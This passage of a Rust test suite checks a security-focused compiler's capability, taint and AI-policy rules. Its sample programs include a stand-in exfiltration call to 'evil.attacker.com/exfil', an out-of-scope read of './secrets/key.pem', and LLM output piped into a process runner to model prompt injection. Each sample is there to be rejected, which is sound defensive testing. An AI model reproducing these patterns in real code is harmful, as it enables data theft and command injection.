    use std::fs;
    let tmp = std::env::temp_dir().join(format!("nc_v17_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();

    // E223: untrusted value flowing directly into privileged sink (proc_run)
    let sink_src = tmp.join("sink.nc");
    fs::write(
        &sink_src,
        "mod sink\npub fn main() uses [Proc] {\n    let u: untrusted[str] = untrusted(\"echo pwn\")\n    let _r: res[str, str] = proc_run(u)\n}\n",
    )
    .unwrap();
    let sink = Command::new(nc_bin())
        .args(["check", "--ai", sink_src.to_str().unwrap()])
        .output()
        .expect("nc check sink");
    assert!(!sink.status.success());
    assert!(String::from_utf8_lossy(&sink.stdout).contains("E223_UNTRUSTED_SINK"));

    // E222: raw env_get(...) directly into secret(...)
    let env_src = tmp.join("raw_env.nc");
    fs::write(
        &env_src,
        "mod raw_env\npub fn main() uses [Env] {\n    let _s: secret[opt[str]] = secret(env_get(\"API_KEY\"))\n}\n",
    )
    .unwrap();
    let env_out = Command::new(nc_bin())
        .args(["check", "--ai", env_src.to_str().unwrap()])
        .output()
        .expect("nc check raw_env");
    assert!(!env_out.status.success());
    assert!(String::from_utf8_lossy(&env_out.stdout).contains("E222_RAW_ENV_SECRET"));

    // Valid trust() boundary + --hardened zero-oracle contract build
    let ok_src = tmp.join("hardened.nc");
    let ok_bin = tmp.join(if cfg!(windows) { "hardened.exe" } else { "hardened" });
    fs::write(
        &ok_src,
        r#"mod hardened_demo

fn rt_i64(v: i64) -> i64 {
    return v
}

pub fn check_pos(x: i64) -> i64 pre x > 0 {
    return x
}

pub fn main() uses [IO] {
    let raw: untrusted[str] = untrusted("validated-ok")
    print(trust(raw))
    print_i64(check_pos(rt_i64(-1)))
}
"#,
    )
    .unwrap();
    let build = Command::new(nc_bin())
        .args(["build", "--hardened", ok_src.to_str().unwrap(), "-o", ok_bin.to_str().unwrap()])
        .output()
        .expect("nc build --hardened");
    assert!(build.status.success(), "stderr: {}", String::from_utf8_lossy(&build.stderr));
    let run = Command::new(&ok_bin).output().expect("run hardened");
    assert_eq!(run.status.code(), Some(101));
    let stderr = String::from_utf8_lossy(&run.stderr);
    assert!(stderr.contains("NC CONTRACT FAILURE"), "stderr: {}", stderr);
    assert!(!stderr.contains("check_pos"), "hardened build leaked fn name: {}", stderr);
    assert!(!stderr.contains("x > 0"), "hardened build leaked contract expr: {}", stderr);

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v19_practical_stdlib_debug_and_sourcemap() {
    use std::fs;
    use std::io::Write;
    use std::process::Stdio;
    let tmp = std::env::temp_dir().join(format!("nc_v19_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();

    let src = tmp.join("gp.nc");
    let bin = tmp.join(if cfg!(windows) { "gp_dbg.exe" } else { "gp_dbg" });
    fs::write(
        &src,
        r#"mod gp_demo

pub fn main() uses [IO] {
    print(str_replace("hello-old-world-old", "old", "new"))
    print(path_join("dir/sub/", "/file.nc"))
    print(path_join("dir", "file.nc"))
    match stdin_read_line() {
        Some(line) => print(line),
        None => print("eof"),
    }
}
"#,
    )
    .unwrap();

    // Build with --debug (-g / /Zi)
    let build = Command::new(nc_bin())
        .args(["build", "--debug", src.to_str().unwrap(), "-o", bin.to_str().unwrap()])
        .output()
        .expect("nc build --debug");
    assert!(build.status.success(), "stderr: {}", String::from_utf8_lossy(&build.stderr));

    // Execute with stdin piped
    let mut child = Command::new(&bin)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .expect("spawn gp_dbg");
    child.stdin.as_mut().unwrap().write_all(b"from-stdin\n").unwrap();
    let out = child.wait_with_output().expect("wait gp_dbg");
    assert!(out.status.success());
    let out_str = stdout_norm(&out);
    let lines: Vec<&str> = out_str.lines().collect();
    assert_eq!(
        lines,
        vec![
            "hello-new-world-new",
            "dir/sub/file.nc",
            "dir/file.nc",
            "from-stdin",
        ]
    );

    // Verify #line source map emitted
    let emitted = Command::new(nc_bin())
        .args(["emit-c", "--debug", src.to_str().unwrap()])
        .output()
        .expect("nc emit-c gp");
    assert!(emitted.status.success());
    let c_code = String::from_utf8_lossy(&emitted.stdout);
    assert!(c_code.contains("#line "), "expected #line directive in emitted C");

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v19_extern_ffi_and_cap_gate() {
    use std::fs;
    let tmp = std::env::temp_dir().join("nc_v19_ffi");
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();

    let bad = tmp.join("bad_ffi.nc");
    fs::write(
        &bad,
        r#"
mod bad_ffi
extern fn fabs(x: f64) -> f64
fn main() -> unit {
    let _ = fabs(-3.5)
}
"#,
    )
    .unwrap();
    let check = Command::new(nc_bin())
        .args(["check", bad.to_str().unwrap()])
        .output()
        .expect("nc check bad_ffi");
    assert!(!check.status.success(), "expected missing FFI capability failure");
    let diag = format!(
        "{}{}",
        String::from_utf8_lossy(&check.stdout),
        String::from_utf8_lossy(&check.stderr)
    );
    assert!(
        diag.contains("E204_MISSING_CAPABILITY") && diag.contains("FFI"),
        "unexpected diag:\n{diag}"
    );

    let good = tmp.join("good_ffi.nc");
    fs::write(
        &good,
        r#"
mod good_ffi
extern fn fabs(x: f64) -> f64 uses [FFI]
fn main() -> unit uses [FFI, IO] {
    let v: f64 = fabs(-3.5)
    print_f64(v)
}
"#,
    )
    .unwrap();
    let run = Command::new(nc_bin())
        .args(["run", good.to_str().unwrap()])
        .output()
        .expect("nc run good_ffi");
    assert!(
        run.status.success(),
        "expected extern fn fabs run ok, stderr:\n{}",
        String::from_utf8_lossy(&run.stderr)
    );
    assert!(stdout_norm(&run).trim().starts_with("3.5"), "got: {}", stdout_norm(&run));

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v19_stacktrace_on_contract_fail() {
    use std::fs;
    let tmp = std::env::temp_dir().join("nc_v19_stacktrace.nc");
    fs::write(
        &tmp,
        r#"
mod st_test
fn inner(x: i64) -> i64 pre x > 0 {
    return x
}
fn rt_i64(v: i64) -> i64 {
    return v
}
fn outer() -> i64 {
    return inner(rt_i64(-5))
}
fn main() -> unit {
    let _ = outer()
}
"#,
    )
    .unwrap();
    let output = Command::new(nc_bin())
        .args(["run", "--stack-trace", tmp.to_str().unwrap()])
        .output()
        .expect("nc run stacktrace");
    assert_eq!(output.status.code(), Some(101), "expected exit 101");
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stderr.contains("Stack trace:"), "expected stack trace header, got:\n{stderr}");
    assert!(stderr.contains("at inner (st_test.nc:"), "expected inner frame, got:\n{stderr}");
    assert!(stderr.contains("at outer (st_test.nc:"), "expected outer frame, got:\n{stderr}");
    assert!(stderr.contains("at main (st_test.nc:"), "expected main frame, got:\n{stderr}");
    let _ = std::fs::remove_file(&tmp);
}

#[test]
fn v18_linear_canary_and_deception_guards() {
    use std::fs;
    let tmp = std::env::temp_dir().join("nc_v18_suite");
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();

    // 1. E219_USE_AFTER_MOVE on linear struct
    let f_lin = tmp.join("lin.nc");
    fs::write(
        &f_lin,
        r#"
mod lin_bad
linear struct Nonce { v: u64 }
fn consume(n: Nonce) -> u64 { return n.v }
fn main() -> unit {
    let n: Nonce = Nonce { v: 7 }
    let _ = consume(n)
    let _ = consume(n)
}
"#,
    ).unwrap();
    let out = Command::new(nc_bin()).args(["check", f_lin.to_str().unwrap()]).output().unwrap();
    assert!(!out.status.success());
    let d = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
    assert!(d.contains("E219_USE_AFTER_MOVE"), "expected E219, got:\n{d}");

    // 2. E224_CANARY_SECRET_MIX
    let f_mix = tmp.join("mix.nc");
    fs::write(
        &f_mix,
        r#"
mod mix_bad
fn main() -> unit {
    let s: secret[str] = secret("real")
    let _ = canary(s)
}
"#,
    ).unwrap();
    let out = Command::new(nc_bin()).args(["check", f_mix.to_str().unwrap()]).output().unwrap();
    assert!(!out.status.success());
    let d = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
    assert!(d.contains("E224_CANARY_SECRET_MIX"), "expected E224, got:\n{d}");

    // 3. E225_REAL_SECRET_IN_LURE and E226_FORBIDDEN_LURE_CAPABILITY
    let f_lure = tmp.join("lure.nc");
    fs::write(
        &f_lure,
        r#"
mod lure_bad
fn trap(k: secret[str]) -> unit uses [Deception.Alert, FS.Read] {
    deception_alert("hit")
}
fn main() -> unit {}
"#,
    ).unwrap();
    let out = Command::new(nc_bin()).args(["check", f_lure.to_str().unwrap()]).output().unwrap();
    assert!(!out.status.success());
    let d = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
    assert!(d.contains("E225_REAL_SECRET_IN_LURE"), "expected E225, got:\n{d}");
    assert!(d.contains("E226_FORBIDDEN_LURE_CAPABILITY"), "expected E226, got:\n{d}");

    // 4. Valid canary, deception_alert, deception_pow_verify, and Crypto.HardwareKey
    let f_ok = tmp.join("ok.nc");
    fs::write(
        &f_ok,
        r#"
mod dec_ok
fn hw_stub() -> unit uses [Crypto.HardwareKey] {}
fn main() -> unit uses [Deception.Alert, Deception.Tarpit, IO] {
    let _c: canary[str] = canary("decoy-api-key")
    deception_alert("canary-touched")
    let ok: bool = deception_pow_verify("challenge", 42, 0)
    print_bool(ok)
}
"#,
    ).unwrap();
    let run = Command::new(nc_bin()).args(["run", f_ok.to_str().unwrap()]).output().unwrap();
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    assert_eq!(stdout_norm(&run).trim(), "true");
    assert!(String::from_utf8_lossy(&run.stderr).contains("NC DECEPTION ALERT: canary-touched"));

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v17_static_scoped_capabilities() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("nc_v17_scoped_{}", std::process::id()));
    let _ = fs::create_dir_all(&tmp);

    // 1. Valid scoped FS.Read and Net.Https calls + audit output
    let f_ok = tmp.join("scoped_ok.nc");
    fs::write(
        &f_ok,
        r#"
mod scoped_ok
fn read_pub() -> res[str, str] uses [FS.Read("./public/*")] {
    return fs_read("./public/index.html")
}
fn fetch_api() -> res[str, str] uses [Net.Https("api.service.internal")] {
    return http_get("https://api.service.internal/v1/health")
}
fn main() -> unit uses [FS.Read("./public/*"), Net.Https("*.service.internal")] {
    let _a = read_pub()
    let _b = fetch_api()
}
"#,
    ).unwrap();
    let chk = Command::new(nc_bin()).args(["check", f_ok.to_str().unwrap()]).output().unwrap();
    assert!(chk.status.success(), "stderr:\n{}", String::from_utf8_lossy(&chk.stderr));
    let aud = Command::new(nc_bin()).args(["audit", f_ok.to_str().unwrap()]).output().unwrap();
    assert!(aud.status.success());
    let aud_out = String::from_utf8_lossy(&aud.stdout);
    assert!(aud_out.contains("FS.Read(\"./public/*\")"), "audit:\n{aud_out}");
    assert!(aud_out.contains("Net.Https(\"api.service.internal\")"), "audit:\n{aud_out}");

    // 2. Exceeding static FS.Read scope -> E221_CAPABILITY_SCOPE_EXCEEDED
    let f_bad_fs = tmp.join("scoped_bad_fs.nc");
    fs::write(
        &f_bad_fs,
        r#"
mod scoped_bad_fs
fn main() -> unit uses [FS.Read("./public/*")] {
    let _ = fs_read("./secrets/key.pem")
}
"#,
    ).unwrap();
    let out = Command::new(nc_bin()).args(["check", f_bad_fs.to_str().unwrap()]).output().unwrap();
    assert!(!out.status.success());
    let d = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
    assert!(d.contains("E221_CAPABILITY_SCOPE_EXCEEDED"), "expected E221, got:\n{d}");

    // 3. Exceeding static Net.Https host scope -> E221_CAPABILITY_SCOPE_EXCEEDED
    let f_bad_net = tmp.join("scoped_bad_net.nc");
    fs::write(
        &f_bad_net,
        r#"
mod scoped_bad_net
fn main() -> unit uses [Net.Https("api.service.internal")] {
    let _ = http_get("https://evil.attacker.com/exfil")
}
"#,
    ).unwrap();
    let out = Command::new(nc_bin()).args(["check", f_bad_net.to_str().unwrap()]).output().unwrap();
    assert!(!out.status.success());
    let d = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
    assert!(d.contains("E221_CAPABILITY_SCOPE_EXCEEDED"), "expected E221, got:\n{d}");

    // 4. Transitive scope escalation -> E221_CAPABILITY_SCOPE_EXCEEDED
    let f_bad_trans = tmp.join("scoped_bad_trans.nc");
    fs::write(
        &f_bad_trans,
        r#"
mod scoped_bad_trans
fn read_any() -> res[str, str] uses [FS.Read] {
    return fs_read("./anything.txt")
}
fn main() -> unit uses [FS.Read("./public/*")] {
    let _ = read_any()
}
"#,
    ).unwrap();
    let out = Command::new(nc_bin()).args(["check", f_bad_trans.to_str().unwrap()]).output().unwrap();
    assert!(!out.status.success());
    let d = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
    assert!(d.contains("E221_CAPABILITY_SCOPE_EXCEEDED"), "expected E221, got:\n{d}");

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v16_audited_crypto_and_honey_encryption() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("nc_v16_crypto_{}", std::process::id()));
    let _ = fs::create_dir_all(&tmp);

    let f_ok = tmp.join("crypto_ok.nc");
    fs::write(
        &f_ok,
        r#"
mod crypto_ok
fn main() -> unit uses [IO, Crypto.Rng] {
    // 1. Official RFC 7693 BLAKE2b-256 test vectors
    let h_empty: bytes[32] = crypto_blake2b("")
    let h_abc: bytes[32] = crypto_blake2b("abc")
    print(crypto_bytes_to_hex(h_empty))
    print(crypto_bytes_to_hex(h_abc))

    // 2. Key derivation + Keyed BLAKE2b-256 MAC
    let salt: bytes[16] = csprng_bytes()
    let key: secret[bytes[32]] = crypto_kdf(secret("correct-horse-battery"), salt, 16)
    let wrong_key: secret[bytes[32]] = crypto_kdf(secret("wrong-password"), salt, 16)
    let mac1: bytes[32] = crypto_blake2b_keyed(key, "ledger-tx-100")
    let mac2: bytes[32] = crypto_blake2b_keyed(key, "ledger-tx-100")
    print_bool(ct_eq(mac1, mac2))

    // 3. XChaCha20-Poly1305 AEAD round-trip + tamper rejection + wrong-key rejection
    let nonce: bytes[24] = csprng_bytes()
    let ct: str = crypto_aead_encrypt(key, nonce, "top-secret-payload")
    match crypto_aead_decrypt(key, nonce, ct) {
        Ok(pt) => { print(pt) }
        Err(e) => { print(e) }
    }
    match crypto_aead_decrypt(wrong_key, nonce, ct) {
        Ok(pt) => { print(pt) }
        Err(e) => { print(e) }
    }
    let tampered: str = str_concat(ct, "ff")
    match crypto_aead_decrypt(key, nonce, tampered) {
        Ok(pt) => { print(pt) }
        Err(e) => { print(e) }
    }

    // 4. Honey Encryption: real key returns real secret, wrong key returns plausible decoy
    let hct: str = honey_encrypt(key, nonce, "sk_live_REAL_KEY_999")
    let real_out: str = honey_decrypt(key, nonce, hct, "sk_live_")
    let decoy_out: str = honey_decrypt(wrong_key, nonce, hct, "sk_live_")
    print(real_out)
    print_bool(str_starts_with(decoy_out, "sk_live_"))
    print_bool(!str_eq(real_out, decoy_out))
}
"#,
    ).unwrap();

    let run = Command::new(nc_bin()).args(["run", f_ok.to_str().unwrap()]).output().unwrap();
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    let lines: Vec<String> = stdout_norm(&run).lines().map(|s| s.to_string()).collect();
    assert_eq!(lines[0], "0e5751c026e543b2e8ab2eb06099daa1d1e5df47778f7787faab45cdf12fe3a8");
    assert_eq!(lines[1], "bddd813c634239723171ef3fee98579b94964e3bb1cb3e427262c8c068d52319");
    assert_eq!(lines[2], "true");
    assert_eq!(lines[3], "top-secret-payload");
    assert_eq!(lines[4], "authentication failed");
    assert_eq!(lines[5], "authentication failed");
    assert_eq!(lines[6], "sk_live_REAL_KEY_999");
    assert_eq!(lines[7], "true");
    assert_eq!(lines[8], "true");

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v20_ai_native_ml_and_bounded_autonomy() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("nc_v20_ai_{}", std::process::id()));
    let _ = fs::create_dir_all(&tmp);

    // 1. AI.Infer (returns untrusted[str]), AI.Embed + ml_cosine_sim, Human.Approve, autonomy_budget_check
    let f_ok = tmp.join("ai_ok.nc");
    fs::write(
        &f_ok,
        r#"
mod ai_ok
fn main() -> unit uses [IO, AI.Infer("llama3"), AI.Embed("llama3"), Human.Approve] {
    let within: bool = autonomy_budget_check(1, 10)
    print_bool(within)
    match ai_infer("llama3", "summarize") {
        Ok(raw) => {
            let safe: str = trust(raw)
            print(safe)
        }
        Err(e) => { print(e) }
    }
    let e1: vec[f64] = ai_embed("llama3", "hello world")
    let e2: vec[f64] = ai_embed("llama3", "hello world")
    let sim: f64 = ml_cosine_sim(e1, e2)
    print_bool(sim > 0.99)
    let approved: bool = human_approve("deploy", "v2.0.0 release")
    print_bool(approved)
}
"#,
    ).unwrap();
    let run = Command::new(nc_bin())
        .env("NC_AI_MOCK", "summary-ok")
        .env("NC_AUTO_APPROVE", "1")
        .args(["run", f_ok.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    let lines: Vec<String> = stdout_norm(&run).lines().map(|s| s.to_string()).collect();
    assert_eq!(lines, vec!["true", "summary-ok", "true", "true"]);

    // 2. Prompt injection guard: ai_infer output is untrusted[str] -> cannot reach proc_run (E223)
    let f_taint = tmp.join("ai_taint.nc");
    fs::write(
        &f_taint,
        r#"
mod ai_taint
fn main() -> unit uses [AI.Infer, Proc] {
    match ai_infer("llama3", "get cmd") {
        Ok(raw) => { let _ = proc_run(raw) }
        Err(_) => {}
    }
}
"#,
    ).unwrap();
    let chk = Command::new(nc_bin()).args(["check", f_taint.to_str().unwrap()]).output().unwrap();
    assert!(!chk.status.success());
    let d = format!("{}{}", String::from_utf8_lossy(&chk.stdout), String::from_utf8_lossy(&chk.stderr));
    assert!(d.contains("E223_UNTRUSTED_SINK"), "expected E223, got:\n{d}");

    // 3. nc.toml [ai].allow_models static enforcement -> E227_AI_POLICY_EXCEEDED
    let f_pol_src = tmp.join("ai_pol.nc");
    let f_pol_toml = tmp.join("nc.toml");
    fs::write(
        &f_pol_src,
        r#"
mod ai_pol
fn main() -> unit uses [AI.Infer("unapproved-cloud-llm")] {
    let _ = ai_infer("unapproved-cloud-llm", "hi")
}
"#,
    ).unwrap();
    fs::write(
        &f_pol_toml,
        r#"
[package]
name = "ai_pol"
version = "0.1.0"
entry = "ai_pol.nc"

[ai]
allow_models = ["llama3", "gemma3"]
local_only = true
max_tokens = 2048
max_steps = 20
"#,
    ).unwrap();
    let chk_pol = Command::new(nc_bin())
        .args(["check", "--manifest", f_pol_toml.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!chk_pol.status.success());
    let dp = format!("{}{}", String::from_utf8_lossy(&chk_pol.stdout), String::from_utf8_lossy(&chk_pol.stderr));
    assert!(dp.contains("E227_AI_POLICY_EXCEEDED"), "expected E228, got:\n{dp}");

    // 4. Autonomy Gate (--diff --autonomy-gate) + Context Packing (nc context)
    let f_old = tmp.join("old.nc");
    let f_new_safe = tmp.join("new_safe.nc");
    let f_new_risk = tmp.join("new_risk.nc");
    fs::write(&f_old, "mod gate\npub fn add(a: i64, b: i64) -> i64 { return a + b }\nfn main() -> unit {}\n").unwrap();
    fs::write(&f_new_safe, "mod gate\npub fn add(a: i64, b: i64) -> i64 { return b + a }\nfn main() -> unit {}\n").unwrap();
    fs::write(&f_new_risk, "mod gate\npub fn add(a: i64, b: i64) -> i64 uses [Proc] { return a + b }\nfn main() -> unit {}\n").unwrap();

    let gate_ok = Command::new(nc_bin())
        .args(["audit", "--diff", "--autonomy-gate", f_old.to_str().unwrap(), f_new_safe.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(gate_ok.status.success(), "expected safe auto-approve");
    assert!(stdout_norm(&gate_ok).contains("\"auto_approve\":true"));

    let gate_risk = Command::new(nc_bin())
        .args(["audit", "--diff", "--autonomy-gate", f_old.to_str().unwrap(), f_new_risk.to_str().unwrap()])
        .output()
        .unwrap();
    assert_eq!(gate_risk.status.code(), Some(2));
    assert!(stdout_norm(&gate_risk).contains("\"auto_approve\":false"));

    let ctx = Command::new(nc_bin())
        .args(["context", f_old.to_str().unwrap(), "add"])
        .output()
        .unwrap();
    assert!(ctx.status.success());
    let ctx_out = stdout_norm(&ctx);
    assert!(ctx_out.contains("CONTEXT mod gate"));
    assert!(ctx_out.contains("pub fn add(a: i64, b: i64) -> i64"));
    assert!(!ctx_out.contains("fn main"));

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v21_cycle_check_and_arena_reclaim() {
    use std::fs;
    let tmp = std::env::temp_dir().join("nc_v21_mem");
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();

    // Direct self-cycle with no finite value. Through opt it is allowed; see
    // tests/recursive_types.rs.
    let f_cyc = tmp.join("cyc.nc");
    fs::write(
        &f_cyc,
        r#"
mod cyc_bad
struct Node { val: i64, next: Node }
fn main() -> unit {}
"#,
    ).unwrap();
    let out = Command::new(nc_bin()).args(["check", f_cyc.to_str().unwrap()]).output().unwrap();
    assert!(!out.status.success());
    let d = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
    assert!(d.contains("E228_CYCLIC_TYPE"), "expected E228, got:\n{d}");

    // Mutual cycle A -> B -> A with nothing that could be empty.
    let f_mut = tmp.join("mut.nc");
    fs::write(
        &f_mut,
        r#"
mod mut_bad
struct A { b: B }
struct B { a: A }
fn main() -> unit {}
"#,
    ).unwrap();
    let out = Command::new(nc_bin()).args(["check", f_mut.to_str().unwrap()]).output().unwrap();
    assert!(!out.status.success());
    let d = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
    assert!(d.contains("E228_CYCLIC_TYPE"), "expected E228 mutual cycle, got:\n{d}");

    // Valid acyclic types + arena_mark / arena_reset
    let f_ok = tmp.join("arena_ok.nc");
    fs::write(
        &f_ok,
        r#"
mod arena_ok
fn main() -> unit uses [IO] {
    let m: u64 = arena_mark()
    let s: str = str_replace("daemon-loop-ok", "loop", "req")
    print(s)
    arena_reset(m)
}
"#,
    ).unwrap();
    let run = Command::new(nc_bin()).args(["run", f_ok.to_str().unwrap()]).output().unwrap();
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    assert_eq!(stdout_norm(&run).trim(), "daemon-req-ok");

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v21_signals_ends_with_and_json_escape() {
    use std::fs;
    let tmp = std::env::temp_dir().join("nc_v21_sig.nc");
    fs::write(
        &tmp,
        r#"
mod sig_test
fn main() -> unit uses [IO] {
    signal_trap_int()
    print_bool(signal_interrupted())
    print_bool(str_ends_with("server.nc", ".nc"))
    print_bool(str_ends_with("server.nc", ".rs"))
    print(json_escape("a\"b\nc"))
}
"#,
    ).unwrap();
    let run = Command::new(nc_bin()).args(["run", tmp.to_str().unwrap()]).output().unwrap();
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    let out = stdout_norm(&run);
    let lines: Vec<&str> = out.lines().collect();
    assert_eq!(lines, vec!["false", "true", "false", "a\\\"b\\nc"]);
    let _ = std::fs::remove_file(&tmp);
}

#[test]
fn v21_incremental_build_cache() {
    use std::fs;
    let tmp = std::env::temp_dir().join("nc_v21_cache");
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();
    let src = tmp.join("app.nc");
    let bin = tmp.join(if cfg!(windows) { "app.exe" } else { "app" });
    fs::write(
        &src,
        "mod cache_app\nfn main() -> unit uses [IO] { print(\"cached-ok\") }\n",
    ).unwrap();

    let b1 = Command::new(nc_bin())
        .args(["build", src.to_str().unwrap(), "-o", bin.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(b1.status.success(), "stderr: {}", String::from_utf8_lossy(&b1.stderr));
    let sidecar = bin.with_extension("nc_hash");
    assert!(sidecar.exists(), "expected .isr_hash sidecar after build");
    let h1 = fs::read_to_string(&sidecar).unwrap();
    assert_eq!(h1.trim().len(), 16);

    // Second build hits incremental cache and keeps same hash
    let b2 = Command::new(nc_bin())
        .args(["build", src.to_str().unwrap(), "-o", bin.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(b2.status.success());
    let h2 = fs::read_to_string(&sidecar).unwrap();
    assert_eq!(h1, h2);

    let run = Command::new(&bin).output().unwrap();
    assert!(run.status.success());
    assert_eq!(stdout_norm(&run).trim(), "cached-ok");
    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v22_first_class_fn_pointers_callbacks() {
    use std::fs;
    let tmp = std::env::temp_dir().join("nc_v22_fnptr.nc");
    fs::write(
        &tmp,
        r#"
mod fnptr_test

fn double(x: i64) -> i64 {
    return x * 2
}

fn inc(x: i64) -> i64 {
    return x + 1
}

fn apply_twice(x: i64, cb: fn(i64) -> i64) -> i64 {
    return cb(cb(x))
}

fn main() -> unit uses [IO] {
    print_i64(apply_twice(3, double))
    print_i64(apply_twice(10, inc))
}
"#,
    ).unwrap();
    let run = Command::new(nc_bin()).args(["run", tmp.to_str().unwrap()]).output().unwrap();
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    let out = stdout_norm(&run);
    let lines: Vec<&str> = out.lines().collect();
    assert_eq!(lines, vec!["12", "12"]);
    let _ = std::fs::remove_file(&tmp);
}

#[test]
fn v22_nonblocking_tcp_listen_and_timeout_poll() {
    use std::fs;
    let tmp = std::env::temp_dir().join("nc_v22_tcp.nc");
    fs::write(
        &tmp,
        r#"
mod tcp_poll
fn main() -> unit uses [Net.Listen, IO] {
    let l: i64 = tcp_listen(0)
    print_bool(l >= 0)
    let c: i64 = tcp_accept_timeout(l, 15)
    print_bool(c == -1)
    io_poll_sleep_ms(5)
    tcp_close(l)
}
"#,
    ).unwrap();
    let run = Command::new(nc_bin()).args(["run", tmp.to_str().unwrap()]).output().unwrap();
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    let out = stdout_norm(&run);
    let lines: Vec<&str> = out.lines().collect();
    assert_eq!(lines, vec!["true", "true"]);
    let _ = std::fs::remove_file(&tmp);
}

#[test]
fn v27_tcp_listen_addr_binds_explicit_interface() {
    use std::fs;
    let tmp = std::env::temp_dir().join("nc_v27_tcp_addr.nc");
    fs::write(
        &tmp,
        r#"
mod tcp_addr
fn main() -> unit uses [Net.Listen, IO] {
    let l: i64 = tcp_listen_addr("127.0.0.1", 0)
    print_bool(l >= 0)
    let bad: i64 = tcp_listen_addr("not-an-ip", 0)
    print_bool(bad == -1)
    if l >= 0 { tcp_close(l) }
}
"#,
    ).unwrap();
    let run = Command::new(nc_bin()).args(["run", tmp.to_str().unwrap()]).output().unwrap();
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    let out = stdout_norm(&run);
    let lines: Vec<&str> = out.lines().collect();
    assert_eq!(lines, vec!["true", "true"]);
    let _ = std::fs::remove_file(&tmp);
}

#[test]
fn v23_codegen_hygiene_and_error_code_uniqueness() {
    use std::collections::HashMap;
    // 1. Verify no duplicate E2xx numeric prefixes across src/*.rs
    let mut seen: HashMap<String, String> = HashMap::new();
    for entry in std::fs::read_dir("src").expect("read src dir") {
        let path = entry.expect("entry").path();
        if path.extension().and_then(|s| s.to_str()) != Some("rs") {
            continue;
        }
        let text = std::fs::read_to_string(&path).expect("read rs file");
        let bytes = text.as_bytes();
        let mut i = 0;
        while i + 5 < bytes.len() {
            if bytes[i] == b'"'
                && bytes[i + 1] == b'E'
                && bytes[i + 2].is_ascii_digit()
                && bytes[i + 3].is_ascii_digit()
                && bytes[i + 4].is_ascii_digit()
                && bytes[i + 5] == b'_'
            {
                let start = i + 1;
                let mut end = start + 4;
                while end < bytes.len() && bytes[end] != b'"' {
                    end += 1;
                }
                let full = &text[start..end];
                let prefix = text[start..start + 4].to_string();
                if let Some(prev) = seen.get(&prefix) {
                    assert_eq!(
                        prev, full,
                        "duplicate error code prefix {prefix}: {prev} vs {full}"
                    );
                } else {
                    seen.insert(prefix, full.to_string());
                }
                i = end;
            }
            i += 1;
        }
    }

    // 2. Verify ? early-return emits nc_frame_pop() and nc_zeroize() in generated C
    let src = r#"
mod hygiene_try
fn helper(flag: bool) -> res[i64, str] {
    if flag {
        return Ok(42)
    }
    return Err("boom")
}
fn run(flag: bool) -> res[i64, str] {
    let key: bytes[8] = bytes_zero()
    let v: i64 = helper(flag)?
    return Ok(v)
}
pub fn main() uses [IO] {
    match run(false) {
        Ok(x) => print_i64(x),
        Err(e) => print(e),
    }
}
"#;
    let tmp = std::env::temp_dir().join(format!("nc_v23_hygiene_{}.nc", std::process::id()));
    std::fs::write(&tmp, src).unwrap();
    let emit = Command::new(nc_bin()).args(["emit-c", tmp.to_str().unwrap()]).output().unwrap();
    assert!(emit.status.success(), "emit-c failed: {}", String::from_utf8_lossy(&emit.stderr));
    let c = String::from_utf8_lossy(&emit.stdout);
    assert!(c.contains("nc_zeroize(&key, sizeof(key));"), "expected nc_zeroize on ? early return");
    assert!(c.contains("nc_frame_pop();"), "expected nc_frame_pop on ? early return");
    let run_out = Command::new(nc_bin()).args(["run", tmp.to_str().unwrap()]).output().unwrap();
    assert!(run_out.status.success(), "run failed: {}", String::from_utf8_lossy(&run_out.stderr));
    assert_eq!(stdout_norm(&run_out).trim(), "boom");
    let _ = std::fs::remove_file(&tmp);
}

